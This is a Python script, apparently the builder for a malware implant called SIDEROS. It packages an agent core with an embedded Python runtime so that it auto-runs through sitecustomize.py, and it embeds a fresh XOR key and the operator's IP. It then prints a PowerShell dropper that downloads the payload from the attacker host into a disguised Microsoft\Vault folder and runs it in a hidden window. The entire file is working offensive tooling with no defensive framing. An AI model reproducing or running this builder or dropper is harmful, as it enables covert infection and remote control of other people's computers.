import urllib.request, zipfile, os, shutil, socket, secrets

def get_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
    except: ip = "127.0.0.1"
    finally: s.close()
    return ip

IP = get_ip()
# Generate and save key to external file for C2 use
XOR_KEY = secrets.token_bytes(32)
with open("secret.key", "wb") as f:
    f.write(XOR_KEY)

PY_URL = "https://www.python.org/ftp/python/3.8.10/python-3.8.10-embed-amd64.zip"

def build():
    if os.path.exists("dist"): shutil.rmtree("dist")
    os.makedirs("dist/pkg")
    
    print(f"[*] SIDEROS BUILDER v5.0")
    print(f"[*] Key saved to 'secret.key': {XOR_KEY.hex()}")
    
    urllib.request.urlretrieve(PY_URL, "dist/py.zip")
    with zipfile.ZipFile("dist/py.zip", "r") as z: z.extractall("dist/pkg")

    # Patch Agent Core with the fresh key
    with open("sideros_core.py", "r") as f:
        code = f.read().replace("YOUR_KALI_IP", IP).replace('SECRET_KEY = b"SIDEROS_ULTRA_SECURE_2026_V1_KEY"', f"SECRET_KEY = {repr(XOR_KEY)}")
    with open("dist/pkg/sitecustomize.py", "w") as f: f.write(code)

    with open("dist/pkg/python38._pth", "w") as f: f.write(".\npython38.zip\nimport site\n")
    shutil.make_archive("dist/sideros_payload", 'zip', "dist/pkg")
    
    dropper = (
        f"$p=\"$env:LOCALAPPDATA\\Microsoft\\Vault\"; "
        f"Stop-Process -Name \"python\" -ErrorAction SilentlyContinue; "
        f"if(Test-Path $p){{Remove-Item \"$p\\*\" -Recurse -Force -ErrorAction SilentlyContinue}}; "
        f"if(!(Test-Path $p)){{New-Item -ItemType Directory -Path $p}}; "
        f"Invoke-WebRequest -Uri \"http://{IP}/sideros_payload.zip\" -OutFile \"$p\\d.zip\"; "
        f"Expand-Archive -Path \"$p\\d.zip\" -DestinationPath $p -Force; "
        f"Start-Process -FilePath \"$p\\python.exe\" -ArgumentList \"sitecustomize.py\" -WorkingDirectory $p -WindowStyle Hidden; "
        f"Remove-Item \"$p\\d.zip\""
    )
    print(f"\n[DROPPER]\n{dropper}\n")

if __name__ == "__main__":
    build()
